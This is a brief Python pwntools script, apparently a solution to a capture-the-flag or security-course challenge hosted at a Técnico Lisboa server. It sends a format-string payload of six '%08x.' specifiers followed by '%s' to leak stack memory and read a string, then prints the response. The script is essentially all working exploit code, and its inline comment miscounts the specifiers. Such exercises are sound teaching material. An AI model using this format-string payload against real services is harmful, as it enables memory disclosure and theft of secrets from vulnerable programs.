from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25191

s = remote(SERVER, PORT, timeout=9999)

payload = b"%08x." * 6 + b"%s" # %08x.%08x.%08x.%08x.%s to read 6 values then a string
s.sendline(payload)

r = s.recvline()
print(r.decode())